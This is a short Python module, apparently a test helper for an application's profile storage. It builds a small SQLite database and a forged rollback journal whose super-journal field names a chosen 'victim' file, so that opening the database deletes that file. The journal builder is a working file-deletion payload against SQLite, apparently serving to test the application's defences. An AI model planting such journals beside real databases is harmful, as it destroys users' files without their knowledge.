"""A SQLite side file that makes whoever opens the database delete another file.

A rollback journal may end with the name of a "super-journal". SQLite replays a journal it
finds beside a database, then deletes the file of that name without looking at what it is.
"""

from __future__ import annotations

import sqlite3
import struct
from contextlib import closing
from pathlib import Path

_MAGIC = bytes.fromhex("d9d505f920a163d7")


def database(folder: Path) -> bytes:
    """A small, healthy profile database."""
    from resume_tailor.storage import db

    path = folder / "small.db"
    with closing(sqlite3.connect(path)) as conn:
        db._migrate(conn)
        conn.commit()
    data = path.read_bytes()
    path.unlink()
    return data


def journal(data: bytes, victim: Path) -> bytes:
    """A journal for the database ``data`` that names ``victim``."""
    page = struct.unpack(">H", data[16:18])[0]
    header = _MAGIC + struct.pack(">IIIII", 0, 0, len(data) // page, 512, page)
    name = str(victim).encode()
    total = sum(byte - 256 if byte > 127 else byte for byte in name) & 0xFFFFFFFF
    return (header.ljust(512, b"\0") + struct.pack(">I", 2**30 // page + 1) + name
            + struct.pack(">II", len(name), total) + _MAGIC)
